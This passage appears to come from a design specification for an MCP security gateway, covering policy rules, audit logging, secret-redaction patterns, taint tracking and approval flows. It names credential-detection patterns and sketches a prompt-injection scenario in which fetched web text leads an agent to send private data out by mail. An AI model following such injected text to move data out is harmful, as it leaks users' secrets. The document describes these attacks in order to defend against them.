- **Rules (v0.1, patterns only, copied from gitleaks at a pinned commit, MIT; spec 007):** AWS access key IDs, GitHub tokens (`ghp_`, `gho_`, `ghs_`, `github_pat_`), Slack tokens (`xox?-`), Google API keys, Stripe live keys, PEM private-key blocks, and JWTs (medium). All are RE2. Each rule has positive and negative unit tests. The suite's plain canary must match none of them (§10.3).
- **Where:** `tools/call` arguments, and `inputResponses` on retries of `tools/call`, `prompts/get`, and `resources/read` (client → server); results (`content` text, `structuredContent` strings, error `message`/`data`, resource text contents) (server → client). Binary and base64 blobs are not scanned in v0.1 (AR-9).
- **Actions (configurable, §6.3):**
  - Requests: default **`deny`**, enforced by this interceptor itself, before and independent of policy (control `secrets:<rule>`). Silently changing an argument would alter what the tool does. `redact` and `audit` are the other options.
  - Results: default **`redact`**, replacing the match with a visible marker `[REDACTED:<rule>]`. The model can see that something was removed; it is never silent.

### 5.6 Policy engine (`internal/policy`)
**Policy model: allow by pin, restrict with `deny` (decision 35).** Three layers, in this order:

| Layer | What it does | Where it lives | Control ID when it blocks |
|---|---|---|---|
| 1. Gateway checks | Secrets in request arguments and `inputResponses` (`secrets.requests: deny`), and MRTR `unsolicited_response`/`unmatched_retry` | Interceptors (§5.5, §5.7); they run **before** policy and do not depend on any policy file | `secrets:<rule>`, `mrtr:<check>` |
| 2. Operator `deny` rules | Restrictions: path prefixes, host allowlists, recipient domains, anything else | The operator's Rego files | `policy:<rule id>` |
| 3. Allow + default-deny | `allow` grants. The embedded **baseline allow** (`baseline-approved-tool`, on by default) grants every **approved** tool. With no `allow`, the call is denied | Baseline bundle + operator Rego | `policy:default-deny` |

The combiner is unchanged: any `deny` → deny; else any `ask` → ask (in v0.1, deny with an `approval_required` record); else any `allow` → allow; else deny. Because operators **restrict with `deny` rules**, a restriction always wins over the baseline allow, and the rule that blocked is named in the audit record and the suite results (FR-004). With `policy.baseline_allow: false`, nothing is allowed unless an operator `allow` rule grants it, and blocks are recorded as `policy:default-deny`.

**Capabilities:** OPA's default capabilities minus **every built-in OPA marks `nondeterministic`**. The list is derived mechanically from the pinned OPA version's capabilities file, not maintained by hand. At OPA `main` on 2026-11-26 that is 11 built-ins: `http.send`, `net.lookup_ip_addr`, `opa.runtime`, `io.jwt.decode_verify`, `io.jwt.encode_sign`, `io.jwt.encode_sign_raw`, `json.match_schema`, `json.verify_schema`, `rand.intn`, `time.now_ns`, `uuid.rfc4122`. This removes network access (T-19), environment access, and nondeterminism (NFR-008) in one rule. A policy that uses one fails to load.

**Evaluation:** queries are prepared at startup. Each evaluation has a 50 ms timeout, and a timeout or error means deny (NFR-005). There is no hot reload in v0.1: policies change when the client restarts the server process.

**Schema:** the decision input is published as a JSON Schema (`schemas/policy-input.v1.json`) and validated in tests. Every `location` in Bulwark, whether in findings, audit records, or policy input, is a **JSON Pointer** (RFC 6901) into the message's `params` or `result`.

Decision input (v0.1):

```json
{
  "server": {"id": "web", "command_digest": "sha256:…"},
  "tool": {"name": "http_post", "pin_status": "approved", "arg_roles": {"url": "egress_url"}, "annotations": {"readOnlyHint": false}},
  "arguments": {"url": "https://api.example.com/v1/upload", "body": "…"},
  "request": {"revision": "2026-07-28", "is_retry": false, "input_responses": null},
  "derived": {"egress_url": [{"scheme": "https", "host": "api.example.com", "port": null}], "fs_path": [], "recipient": [], "args_bytes": 812},
  "findings": [{"analyzer": "text.imperative", "severity": "medium", "location": "/arguments/body"}],
  "mode": "enforce"
}
```

`server.id` is the name the operator gave the wrapped server, and `command_digest` identifies what was launched. Both come from Bulwark, not from the server. `tool.arg_roles` comes from the operator's configuration, which is trusted like the policy files. It is **not** stored in the pin: a second copy could only go stale (decision 39). The configuration digest is in the audit log's `start` record.

Example operator policy. Restrictions are `deny` rules keyed on the **server and the declared argument role**. A third rule makes sure a tool approved later can't slip past them. Each `derived.<role>` is a list with one element per value (decision 40). An element is `null` when the value didn't parse or a **required** declared argument is absent, and the rule then **denies**, failing closed. The policy tests in §10.1 check this case for every restriction.

```rego
package bulwark.authz

# Rego v1 syntax (the default in OPA 1.x, so no `import rego.v1` is needed).

# Restrictions are keyed on the server and the declared argument role, not on
# tool names (the server picks those). Each check is a named helper rule used as
# `not helper(x)`: for a null element (unparseable or absent value) the helper is
# undefined, `not` is true, and the call is denied. (Writing `not u.host in {...}`
# inline does NOT fail closed: with u null the whole rule body is undefined and
# the rule never fires. Verified on OPA v1.22.4, spec 006.)

# Arguments declared as fs_path on the "fs" server must stay inside the workspace.
deny contains "fs-workspace-only" if {
	input.server.id == "fs"
	some p in input.derived.fs_path
	not path_ok(p)
}

path_ok(p) if startswith(p.path, "/workspace/")

# Arguments declared as egress_url on the "web" server must target an approved host.
deny contains "http-allowlist" if {
	input.server.id == "web"
	some u in input.derived.egress_url
	not host_ok(u)
}

host_ok(u) if u.host in {"api.example.com"}

# On these servers, a tool runs only after its arguments were reviewed: it declares
# roles, or the operator listed it as having no sensitive arguments. A tool approved
# later without either is denied, so it can't slip past the two rules above.
deny contains "roles-reviewed" if {
	input.server.id in {"fs", "web"}
	count(input.tool.arg_roles) == 0
	not input.tool.name in {"list_allowed_directories", "fetch_note"}
}
```

Policy tests (`bulwark policy test`, §10.1) include: each restriction blocks **with the baseline allow enabled**; the right rule ID is reported; a `null` element denies; and a policy using a removed built-in fails to load. Policies are also type-checked against the input schema at load time, so a misspelled field fails to load instead of never matching (decision 42).

**Derived attributes** are computed only for declared roles, as lists (one element per string value; array arguments give one per item). An element is `null` when the value doesn't parse or a required (per the pinned `inputSchema`) declared argument is absent:
| Role | Element | `null` when |
|---|---|---|
| `fs_path` | `{"path"}`: `path.Clean` of the absolute path | Not a string, relative, or contains NUL. Lexical only (AR-10) |
| `egress_url` | `{"scheme", "host" (lowercased), "port"}`, parsed with `net/url` | No scheme or host, or a non-ASCII host. Allowlists use punycode; there is no IDNA conversion (decision 41) |
| `recipient` | `{"address", "domain"}`, lowercased | Not exactly one `@`, an empty side, or non-ASCII |

### 5.7 Multi Round-Trip Requests (FR-035)
MRTR applies to all three methods that may return `input_required` under 2026-07-28: `tools/call`, `prompts/get`, and `resources/read`. Bulwark handles all three the same way.

- **Recording:** when a result has `resultType: "input_required"`, Bulwark records `{server_id, method, target (tool name, prompt name, or resource URI), requestState or empty, inputRequests keys, time}` in a bounded table (64 entries, 10-minute TTL). It runs the analyzers on the request text (elicitation messages, sampling prompts) and forwards the result unchanged.
- **Retry detection:** a later request with the same method that carries `inputResponses` or `requestState` is a **retry**.
- **Matching:** the retry is matched on server, method, target, and the exact `requestState`. When the original result had **no** `requestState`, the match is the most recent entry for that server, method, and target whose requested keys include every key in `inputResponses`. If two such entries exist with different key sets, the retry is ambiguous and treated as unmatched.
- **Checks (MRTR interceptor, before and independent of policy):**
  - keys in `inputResponses` that were never requested → `mrtr:unsolicited_response`
  - a retry with no match → `mrtr:unmatched_retry`
  - secrets in `inputResponses` → `secrets:<rule>` (§5.5)

  In `enforce` mode each of these blocks the retry. `requestState` is passed through byte-for-byte and never parsed.
- **`tools/call` retries** then go through the rest of the `tools/call` chain (pin check, policy), with `request.is_retry = true`. **`prompts/get` and `resources/read` retries** get the MRTR checks above. Policy evaluation for those methods is v0.2 (AR-8).
- Scenario L-08 attributes the `secrets:<rule>` control on a `tools/call` retry. A unit and integration test covers the same checks on `resources/read`.

### 5.8 Audit log (`internal/audit`)
- **Files:** `<state_dir>/audit/<server_id>/<UTC start time>-<pid>.jsonl`, one hash chain per file (one per process).
- **Chain:** each record's `hash` = SHA-256(`prev_hash` ‖ canonical record without `hash`). The first record (`event: "start"`) uses a fixed genesis value and records the Bulwark version, config digest, policy bundle digest, pin store digest, mode, and `command_digest`.
- **Durability:** each record is written and flushed as one line. `fsync` runs every second and on exit. **If the audit log can't be written in `enforce` mode, every call is denied**, so nothing goes unrecorded.
- **Privacy defaults:** arguments are stored as an HMAC-SHA-256 value (`args_mac`) under a random per-install key (`<state_dir>/audit.key`, `0600`) plus their size; raw argument values are not logged. A plain SHA-256 digest of a short path or ID could be reversed by guessing; the keyed form can't be without the key, which stays out of exported logs. Equal arguments still produce equal values, so investigators can correlate calls. Findings carry only redacted, truncated excerpts (T-10).
- **`audit verify`** recomputes every chain and reports the first broken record. It also states the limit in AR-6: a truncated tail or a wholly rewritten file cannot be detected without an external anchor (v0.2).

### 5.9 Attack suite internals
- **Replay client: scripted raw JSON-RPC, not the SDK.** A replay script lists the exact messages to send and what to wait for. This gives exact control over the revision on the wire (including the 2025-11-25 `initialize` path) and lets scripts send deliberately odd messages, such as duplicate keys or mixed revisions, to test FR-028 and FR-036. The official Go SDK is used **only inside the lab servers**. A v1.7.0 SDK server answers a legacy `initialize` at the client's version when it is supported and older than 2026-07-28 (`negotiatedVersion` in `mcp/shared.go` at tag v1.7.0), so no per-connection pin is needed.
- **Lab binary:** `lab/cmd/bulwark-lab <scenario-server>` runs one lab server. It refuses to start without `BULWARK_LAB=1` and prints the `LAB ONLY` banner (FR-008). `tools/ci-summary` renders `results.json` (§6.8) into the job summary.
- **Observation log:** lab servers append `{"scenario", "event": "call"|"exfil", "tool", "canary"}` lines to `$BULWARK_LAB_OBS`. Observables (§1.4) are computed from this log plus the replay transcript.
- **Conditions and attribution:** for each scenario × condition × revision × control, the suite starts a fresh temp directory and process tree, then asserts the observables and the control IDs found in the audit log (FR-004). Results go to `results.json` (§6.8).
- **Determinism (NFR-008):** no wall-clock dependence (an injected clock in Bulwark and the lab), a fixed random seed for the ID prefix in test mode, and no parallel writes to one observation log.

### 5.10 Deferred components (interfaces only)
| Component | Version | Hook in v0.1 |
|---|---|---|
| Taint tracker | v0.2 | `request` object reserves `session.taint`; interceptors run per session |
| Approval broker | v0.2 | `ask` decisions already produce `approval_required` records with the policy ID. Under 2026-07-28, the broker could answer the client with its own `input_required` (an elicitation), since a gateway acts as a server to the client. Open question for v0.2 |
| Injection classifier | v0.3 | Analyzer interface accepts a scorer; findings carry `severity` from a threshold |
| OTel / OCSF export | v0.3 | Audit records map onto OCSF **API Activity (class_uid 6003)**, category Application Activity (6), confirmed in the OCSF schema repository |

### 5.11 v0.2: the aggregating gateway (`bulwark serve`, FR-041)
`bulwark serve --config FILE` starts one gateway for every server in the configuration that has a `command:` or `url:` (§6.3). `bulwark wrap` stays as it is, for one stdio server. They share the pipeline; `serve` adds a router in front of it.

```mermaid
flowchart LR
  C["MCP client"] <-->|"stdio (TB1)"| R["Router<br/>namespaces · IDs · discover · listen"]
  R --> T["Taint tracker<br/>(one per process)"]
  R <--> P1["Pipeline: fs<br/>pins · analyzers · policy · secrets"]
  R <--> P2["Pipeline: web"]
  R <--> P3["Pipeline: mail"]
  P1 <-->|"stdio child (TB3)"| U1["fs server"]
  P2 <-->|"stdio child (TB3)"| U2["web server"]
  P3 <-->|"Streamable HTTP (TB6)"| U3["mail server"]
  B["Approval broker"] --- R
```

| Concern | Design | Why |
|---|---|---|
| Revision | `serve` speaks **2026-07-28 only**, to the client and to every upstream; a 2025-11-25 client or upstream is refused at startup or on first contact in `enforce` and audited otherwise. `wrap` keeps both revisions | Bulwark is revision-aware, not a translator (§1.3). Aggregating a 2025-11-25 handshake with 2026-07-28 upstreams would need translation |
| Discovery | Bulwark answers the client's `server/discover` itself: `supportedVersions: ["2026-07-28"]`, the union of the upstreams' `tools`, `prompts`, `resources` and `completions` capabilities (others are left out, since nothing routes them), and `instructions` built from each server's **approved, analyzer-clean** instructions under a `[server_id]` heading. `ttlMs` is the smallest upstream `ttlMs`, and `cacheScope` is `private` if any upstream's is | The client sees one server; poisoned instructions are already stripped per server (FR-033) |
| Listings | For each client `tools/list`, Bulwark lists every upstream in full (bounded by `limits`), applies each server's pin view, prefixes names, and pages the merged list with its own opaque cursor | Upstream cursors are per upstream and can't be merged; Bulwark's pin view already works on whole listings (decision 45) |
| Names | `<server_id>__<name>` for tools and prompts; resource URIs unchanged; an identical URI or template string listed by two servers is left out of the merged listing and audited (`aggregate:uri_conflict`), and a read of any URI two servers claim is refused (Routing) | FR-041, T-23 |
| Routing | `tools/call` and `prompts/get` are routed by the name's prefix, which is stripped before the call enters that server's pipeline, so pins, policy and audit see the server's own names; an unknown prefix gets `-32602` "Unknown tool". `resources/read` goes to the **one server that claims the URI**, by listing it exactly or by a matching template (RFC 6570 Level 1 only; templates with operators never match). An exact listing does not beat another server's template; two claimants → refused (`aggregate:uri_conflict`) whether or not both are up, none → refused (`aggregate:unknown_uri`), checked at request time. `completion/complete` routes by its `ref`: a prompt `ref.name` by prefix, a resource `ref.uri` to the one server that declared that exact template string, else by the URI rule. Any other method (including `resources/subscribe`, `resources/unsubscribe`, `logging/setLevel` and `ping`, which 2026-07-28 removed) is answered by Bulwark or refused with `-32601`, **never broadcast** | Routing by bare name, or by first match, would let one server shadow another (T-23) |
| Request IDs | Bulwark assigns its own IDs upstream (the reserved ID space of §5.1) and maps responses back; `progressToken`s are forwarded unchanged to the routed upstream only, and a `notifications/progress` is forwarded to the client only from the upstream that holds the request its token belongs to; others are dropped and audited | One client ID space, many upstreams |
| Cancellation | A client `notifications/cancelled` is routed to the upstream that holds that request: forwarded on stdio, a closed response stream on HTTP (FR-040) | Transport-specific (2026-07-28 cancellation page) |
| Change notifications | When the client opens `subscriptions/listen`, Bulwark **splits the filter per server**: each `*ListChanged` boolean goes to every server with that capability, and each URI in `resourceSubscriptions` (which replaces `resources/subscribe` in 2026-07-28) only to its owner by the URI rule. The client's acknowledgment holds a boolean if at least one upstream acknowledged it, and a URI if its owner did. Upstream notifications are tagged with the **client's** `subscriptionId`; `resources/updated` is forwarded only for a URI that server acknowledged (or a sub-resource of one) and owns. A client cancel goes to every part, a restarted server gets its parts re-opened, and only an acknowledged upstream `list_changed` invalidates the merged listings, so a server can't force relistings | One client subscription, many upstreams, and no server sees or spoofs another's URIs (T-23) |
| Failure isolation | An upstream that won't start, exits, or times out is marked down: its items leave the listings (with a `list_changed` to a subscribed client), calls to it get an error, and the others keep working. It is restarted with backoff up to `restart_limit` (default 3) | FR-041 |
| Audit | One audit stream per server (`audit/<server_id>/`), plus `audit/_gateway/` for router events (broker and taint records go to the stream of the server whose call caused them); server IDs can't start with `_` (FR-041), so no server shares it | Per-server chains keep `audit verify --server-id` working |

### 5.12 v0.2: taint tracker (`internal/taint`, FR-042)
| Item | Design |
|---|---|
| State | One set per gateway process, `session.taint ⊆ {private, untrusted}`, monotonic. Held by the router, so it spans every server |
| Labels | From configuration: `labels:` per tool, prompt or resource URI pattern, each a subset of `private_source`, `untrusted_source`, `egress_sink`. Labels are operator input, like `arg_roles` (decision 39), and are not stored in pins |
| Unlabeled | Counts as `untrusted_source` **and** `egress_sink` (decision 52). A resource URI that matches none of its server's patterns is unlabeled and gets a `taint.unmatched_uri` record and one warning; a URI a server may resolve differently from a plain split (a `.` or `..` segment, `%2F`, `%2E`, `%5C` or `\`) gets every pattern's labels plus the unlabeled default, and a `taint.ambiguous_uri` record (decision 65) |
| When labels apply | When Bulwark delivers **any** response from an item to the client: a result (with or without `isError`), a JSON-RPC error, or an `input_required` (its elicitation or sampling text reaches the user or the model). Only a call Bulwark blocks, or a transport failure answered with Bulwark's own error, adds nothing. A response Bulwark can't attribute to a tracked call (unknown, or evicted from the bounded pending map) adds both `private` and `untrusted` (decision 65) |
| Check | **Last in each server's chain** (after policy, so only calls Bulwark forwards are tracked), for each `tools/call`, `prompts/get` and `resources/read` (arguments and URIs leave the gateway too): if `session.taint` holds both and the item is a sink or unlabeled → block `taint:trifecta` if the **called server's** mode is `enforce`, record it in `warn`. MRTR retries and broker retries are checked like first calls |
| Policy | `input.session.taint` (sorted list) and `input.tool.labels` are in the decision input; policies can be stricter (for example deny sinks once `untrusted` alone is set) but can't un-block a `taint:trifecta`, which runs after them |
| `wrap` | Taint also runs in `wrap`, for the one server's tools |
| Audit | A `taint` record each time the set grows, in the stream of the server whose response caused it: the label, the item, and the record ID of the call |

Worked example (L-09): `notes__read_note` (`private_source`) → session `{private}`; `web__fetch` (unlabeled) returns injected text → `{private, untrusted}`; `mail__send` (`egress_sink`) → blocked `taint:trifecta`. Under `none` the canary reaches the sink.

### 5.13 v0.2: approval broker (`internal/broker`, FR-043)
```mermaid
sequenceDiagram
  participant C as Client (shows the user)
  participant B as Bulwark
  participant U as Upstream
  C->>B: tools/call mail__send {to, body} (id 7)
  B->>B: policy → ask (policy:external-recipient)
  B-->>C: InputRequiredResult: inputRequests {"bulwark.approve": elicitation/create (form)}, requestState = signed token
  C->>B: tools/call mail__send {to, body} (id 8), inputResponses {"bulwark.approve": accept}, requestState
  B->>B: verify HMAC, expiry, single use, argument digest, then re-run pin, taint, secrets and policy
  B->>U: tools/call send {to, body} (Bulwark's own id; no inputResponses, no requestState)
  U-->>B: result
  B-->>C: result (id 8)
```

| Item | Design |
|---|---|
| Eligibility | The client declares `elicitation` (form mode; an empty object counts) in this request's `io.modelcontextprotocol/clientCapabilities`. Otherwise `ask` = deny with `approval_required`, as in v0.1 |
| Taint first | Before it prompts, the broker runs the taint check (§5.12) on the call. A call that taint would block is blocked at once with `taint:trifecta`, so the user is never asked to approve a call that can't go through |
| Prompt | One `elicitation/create` input request under the key `bulwark.approve`: a message naming the server, the tool and the policy IDs, then **every argument key**, each value terminal-safe (FR-029) and truncated on its own to 256 bytes with a visible `…(N more bytes)` marker; a schema with one boolean field `approve`. If the keys and markers alone don't fit in 4 KiB, the call is denied (`broker:approval_too_large`) instead of prompting |
| Token | `requestState = "bwk1." base64url(JCS{v:1, server, tool, args: sha256(JCS(arguments)), policies, exp, nonce}) "." base64url(HMAC-SHA256(key, payload))`. The fixed prefix tells Bulwark's own round trip from an upstream's: a `bwk1.` retry is checked by the broker **before** the MRTR check (FR-035), which never sees it; a server that uses the prefix itself only breaks its own retries. Key: 32 random bytes generated **in memory at process start and never stored**, so nothing on disk can mint approvals and a token from an earlier process is invalid. `exp` = now + `broker.approval_ttl` (default 120 s) |
| Retry check | Signature valid, not expired, nonce unused (an in-memory set for the process), same server and tool, `sha256(JCS(arguments))` equal to `args`, and `inputResponses["bulwark.approve"]` is `accept` with `approve: true`. Any failure → block (`broker:invalid_state`, `broker:expired`, `broker:replay`, `broker:args_changed`, `broker:declined`) |
| Re-check | A retry that passes the token checks then runs the **full pipeline again** (pin view, analyzers, taint, secrets, policy). The token only turns this call's `ask` from the signed `policies` into `allow`; any `deny`, a new `ask`, `taint:trifecta` or a pin change since the prompt still blocks |
| Forwarding | The original call, without `inputResponses` or `requestState`. An upstream `input_required` for it goes through FR-035; its retry is covered only if its argument digest still equals `args` (decision 54, review of design 04), and it is re-checked like any retry |
| What it doesn't stop | A client that auto-accepts elicitations (AR-12) |

### 5.14 v0.2: Streamable HTTP upstream (`internal/upstream/httpup`, FR-040)
| Item | Design |
|---|---|
| Interface | `httpup.Run` reads the lines the per-server proxy would write to a child's stdin and writes back what a child would print; `proxy.Run` uses it in place of `exec` when a server has `url:`. The pipeline and the router don't know which (decision 61). `url:` is accepted by `serve` only; `wrap` stays stdio |
| Requests | One POST per client request: `Content-Type: application/json`, `Accept: application/json, text/event-stream`, `MCP-Protocol-Version`, `Mcp-Method`, `Mcp-Name` and `Mcp-Param-*` computed from the **serialized body Bulwark forwards** (after the pipeline), with the Base64 sentinel where required. `Mcp-Param-*` annotations come from that server's latest `tools/list`. Bulwark sends no notifications upstream on HTTP |
| Responses | Bulwark sends `Accept-Encoding: identity` and refuses any other `Content-Encoding`, so sizes are real bytes. `application/json`: one message. `text/event-stream`: a line-based SSE reader that accepts `data:` lines and comments, bounds every line, event and response by `max_message_bytes`, applies `notifications_per_second` to request streams as well as the listen stream, and ends at the final response for the request ID. Each message goes through the same strict parser as stdio (FR-028) |
| Status codes | 2xx → as above; 400/404 with a JSON-RPC error → that error to the client; other statuses → a gateway error (`-32603`, "upstream HTTP <code>") and an audit record. Redirects are never followed |
| Listen stream | One long-lived `subscriptions/listen` POST per subscribed client; notifications held to `notifications_per_second`. It has no idle or total timeout (TCP keep-alive detects a dead peer). If it drops, the whole client listen ends: the other parts are cancelled, the client gets its listen result and listens again, and an `http.listen_closed` record is written (decision 62) |
| Timeouts | `http_connect_timeout` 10 s, `http_response_header_timeout` 30 s, `http_idle_timeout` 60 s between events, and a total `http_request_timeout` (default 300 s) per request stream that comment keep-alives don't extend. The listen stream has neither, because a quiet server may send no keep-alives |
| TLS and tokens | `https` with system roots and no skip-verify option; `http` only for IP literals in `127.0.0.0/8` or `::1` (a name like `localhost` doesn't count). `Authorization: Bearer <token>` from `token_env` or `token_file`, only to the configured origin; the token value is added to the redaction list for audit and stderr |
| Not supported | 2025-11-25 HTTP (sessions, GET stream, server requests on SSE), HTTP+SSE (2024-11-05), OAuth, and HTTP proxies: proxy environment variables are ignored, so every connection goes to a configured upstream (NFR-014) |

### 5.15 v0.2: audit anchors (FR-047)
`bulwark audit checkpoint [--server-id ID]` prints one RFC 8785 JSON line per audit file: `{"at": "<RFC 3339>", "head": "sha256:…", "records": N, "stream": "<server_id>/<file>"}`. It `fsync`s each file first and counts only newline-terminated records, so an anchored record can't be lost in a crash or be half-written. The operator stores the output where the agent and the servers can't write (another machine, a ticket, a signed commit). `bulwark audit verify --anchor FILE` checks each anchor line on its own, so checkpoints can be appended to one file over time: `MISSING` if the file is gone, `TRUNCATED` if it has fewer than `records` valid records, `MISMATCH` if record `records` doesn't hash to `head`, each exit 3. It also verifies every chain as before and marks files no line names `(not anchored)`. This detects truncation, deletion and wholesale rewrites from before the anchor, which the chain alone can't (AR-6). Records after a file's newest anchor, and files created after it, have only the chain's protection; the command's closing note and the README say so. Anchors are not signed: a key on the same machine helps no more than storing the anchor elsewhere (decision 63).

### 5.16 v0.2: prompt and resource-template pinning (FR-048)
The pin store gains two item kinds next to `tools` and `metadata`: `prompts` (from `prompts/list`) and `resource_templates` (from `resources/templates/list`), fingerprinted with the same JCS whole-object rule (§5.3, `schema_version: 2`; a v1 file is read and upgraded on the next save, and v0.1 already refuses a `schema_version` it doesn't know, so a downgrade fails closed). In `enforce`, an unapproved, changed or high-finding prompt is removed from `prompts/list` and `prompts/get` for it is refused (`pin:unapproved`, `pin:changed`); a resource template likewise (keyed by `uriTemplate`), and a `resources/read` is refused when its URI matches a removed template and no visible template or resource from the latest `resources/list` (Level 1 matching; a removed template beyond Level 1 matches by its literal prefix, erring toward refusal). Refusals are `-32602` (`-32002` under 2025-11-25). Each kind has its own view: `prompts/list_changed` and `resources/list_changed` mark it stale, and spec 003's re-check rules apply per kind (decision 64). Concrete resources from `resources/list` stay analyzed-only (decision 56). The `tools` CLI takes `--prompt NAME` and `--resource-template URI_TEMPLATE` wherever it takes a tool name.

---

## 6. Interfaces and data model ✅

### 6.1 CLI (v0.1)
```
bulwark wrap    [--server-id ID] [--mode learn|warn|enforce] [--config FILE] [--state-dir DIR] -- <command> [args...]
bulwark serve   [--config FILE] [--state-dir DIR]                            # v0.2: every server with command: or url:
bulwark tools   list    --server-id ID [--json]                            # exit 3 if anything needs review
bulwark tools   diff    --server-id ID [TOOL | --metadata | --command]
bulwark tools   approve --server-id ID (TOOL | --metadata) [--fingerprint sha256:…]
bulwark tools   approve --server-id ID --all --fingerprints FILE           # skips any item with a high finding
bulwark tools   reject  --server-id ID (TOOL | --metadata)
bulwark tools   approve --server-id ID --command --fingerprint sha256:…      # after the server's command_digest changed
bulwark policy  test    [--policy-dir DIR]... [--input FILE]
bulwark audit   verify  [--server-id ID | FILE...]
bulwark audit   tail    [--server-id ID] [--event TYPE] [--follow] [--json]
bulwark audit   checkpoint [--server-id ID]                                 # v0.2 (FR-047)
bulwark audit   verify  --anchor FILE [--server-id ID]                      # v0.2 (FR-047)
bulwark version
```
| Exit code | Meaning |
|---|---|
| 0 | Success |
| 1 | Error (bad configuration, unreadable files) |
| 2 | Usage error |
| 3 | Check failed (`audit verify` found a broken chain; `policy test` failed; `tools list` found items to review; `tools approve` refused a stale or mismatched fingerprint) |
| upstream's code | `wrap`: the upstream's exit code; **70** if Bulwark itself failed. Because an upstream may also exit with 70, a Bulwark failure is also reported as a `bulwark:`-prefixed stderr line and a `stop` audit record with `reason: internal_error` |

Defaults: `--mode warn` (safe to try; nothing is blocked); `--state-dir` = `$XDG_STATE_HOME/bulwark` (`~/.local/state/bulwark`); config from `--config`, then `$BULWARK_CONFIG`, then `$XDG_CONFIG_HOME/bulwark/config.yaml`.

### 6.2 MCP client configuration
Adoption is a one-line change in the client's server entry (G1):
```json
{
  "mcpServers": {
    "fs": {
      "command": "bulwark",
      "args": ["wrap", "--server-id", "fs", "--mode", "enforce", "--",
               "npx", "-y", "@modelcontextprotocol/server-filesystem@<exact-version>", "/workspace"]
    }
  }
}
```

### 6.3 Configuration file (`version: 1`)
YAML, validated by a strict typed loader; the JSON Schema `schemas/config.v1.json` is published for editors (decision 44). Unknown keys are errors. An invalid config in `enforce` mode stops `wrap` from starting (fail closed).
```yaml
version: 1
servers:                       # keyed by --server-id
  fs:
    mode: enforce
    pin_recheck_max_age: 300s
    pin_recheck_min_age: 30s
    arg_roles:                 # trusted operator input; not stored in pins (decision 39)
      read_file:  { path: fs_path }
      write_file: { path: fs_path }
  web:
    mode: warn
    arg_roles:
      http_post: { url: egress_url }
  # v0.2 (bulwark serve): a server with command: or url: is started or reached by the gateway
  notes:
    command: ["npx", "-y", "@example/notes-server@1.2.3"]
    labels:                    # FR-042; unlabeled items count as untrusted source + sink
      tools:     { read_note: [private_source] }
  mail:
    url: https://mcp.example.com/mcp      # FR-040: 2026-07-28 Streamable HTTP
    token_env: MAIL_MCP_TOKEN             # or token_file: ~/.config/bulwark/mail.token
    labels:
      tools:     { send: [egress_sink], list_inbox: [private_source, untrusted_source] }
      prompts:   {}
      resources: { "mail://inbox/**": [private_source, untrusted_source] }
broker:                        # v0.2 (FR-043)
  enabled: true
  approval_ttl: 120s
policy:
  baseline_allow: true         # allow approved tools; restrictions are deny rules (§5.6)
  dirs: ["~/.config/bulwark/policies"]
  eval_timeout: 50ms
analyzers:
  enabled: [unicode.hidden, text.imperative, text.cross_reference, schema.side_channel]   # [] disables all
secrets:
  requests: deny               # deny | redact | audit (enforced by the gateway, not by policy)
  results: redact              # redact | audit
mrtr:
  mode: enforce                # enforce | audit (unsolicited and unmatched MRTR checks, §5.7)
limits:
  max_message_bytes: 4194304
  max_depth: 64
  max_outstanding_requests: 256
  notifications_per_second: 20
  gateway_request_timeout: 10s  # Bulwark's own discover and re-check requests only
  http_connect_timeout: 10s     # v0.2 (FR-040, T-25)
  http_response_header_timeout: 30s
  http_idle_timeout: 60s
  http_request_timeout: 300s    # total per request stream; keep-alives don't extend it
  restart_limit: 3              # v0.2: serve restarts a failed stdio upstream at most this often
```
The v0.2 keys are additive: a v0.1 file stays valid, and `version` stays `1`. A server with both `command` and `url`, or a `token_*` without `url`, is an error.

### 6.4 Pin store (`pins/<server_id>.json`, `schema_version: 2`)
```json
{
  "schema_version": 2,
  "server_id": "fs",
  "command_digest": "sha256:…",
  "metadata": {"fingerprint": "sha256:…", "snapshot": {"instructions": "…"}, "approved_at": "2026-12-01T10:00:00Z"},
  "tools": {
    "read_file": {
      "fingerprint": "sha256:…",
      "snapshot": {"name": "read_file", "description": "…", "inputSchema": {}},
      "exclude_fields": [],
      "status": "approved",
      "approved_at": "2026-12-01T10:00:00Z",
      "findings_at_approval": []
    }
  }
}
```
The `prompts` (by `name`) and `resource_templates` (by `uriTemplate`) maps hold pin objects of the same shape (v0.2, spec 014; §5.16). Version 1 (v0.1) had only `metadata` and `tools`: v0.2 reads it with the two maps empty, keeps a one-time copy as `<server_id>.json.v1.bak`, and saves version 2. v0.1 refuses version 2, so the upgrade is one-way.

`status` is `approved`, `rejected`, or `pending`. Approval happens only through the CLI (or `learn` mode), never through MCP.

**Observation file** (`pins/<server_id>.observed.json`, spec 005): the gateway writes what it **observed**: the `command` (digest, argv, executable path and hash), and per tool and for the metadata the latest fingerprint, snapshot, `first_seen`, and findings, plus duplicate names. Each complete listing replaces the tool set; the file is written only when something changed, and each listing is capped at 1,000 tools and 16 MiB. The gateway never writes the pins file outside `learn` mode, so server-supplied data reaches the pins file only through an explicit, fingerprint-checked approval (`tools approve --fingerprint`).

### 6.5 Audit record
```json
{
  "v": 1,
  "seq": 1042,
  "ts": "2026-12-01T10:03:22.118Z",
  "event": "call_decision",
  "server_id": "web",
  "revision": "2026-07-28",
  "direction": "c2s",
  "method": "tools/call",
  "tool": "http_post",
  "jsonrpc_id": 9,
  "args_mac": "hmac-sha256:…",
  "args_bytes": 812,
  "decision": "deny",
  "controls": ["secrets:aws-access-key"],
  "findings": [{"analyzer": "secrets", "rule": "aws-access-key", "severity": "high", "location": "/arguments/body"}],
  "latency_us": {"gateway": 410, "upstream": null},
  "prev_hash": "sha256:…",
  "hash": "sha256:…"
}
```
**Event types:** `start`, `stop`, `metadata`, `tools_list`, `pin_event`, `call_decision`, `mrtr_input_required`, `server_request`, `protocol_violation`, `limit_exceeded`, `rate_limited`, `audit_error`. The `controls` field is what the suite reads for attribution (FR-004).

### 6.6 Error responses Bulwark generates
| Situation | Response to the sender | Why this form |
|---|---|---|
| Call to a hidden or unapproved tool | JSON-RPC error `-32602`, message `Unknown tool: <name>` | The same answer a server gives for a tool it doesn't list (MCP 2026-07-28 tools spec; Go SDK uses the same code), so hiding doesn't leak the tool's existence |
| Policy deny or `approval_required` | **Tool result** with `isError: true` (and `resultType: "complete"` under 2026-07-28); text: `Blocked by MCP Bulwark (<control>). The call was not sent to the server.` (for example `policy:http-allowlist`; MRTR blocks on `tools/call` use the same form) | The spec says clients SHOULD show tool execution errors to the model, so it can adjust instead of retrying blindly. The text contains only operator-defined IDs, never request data |
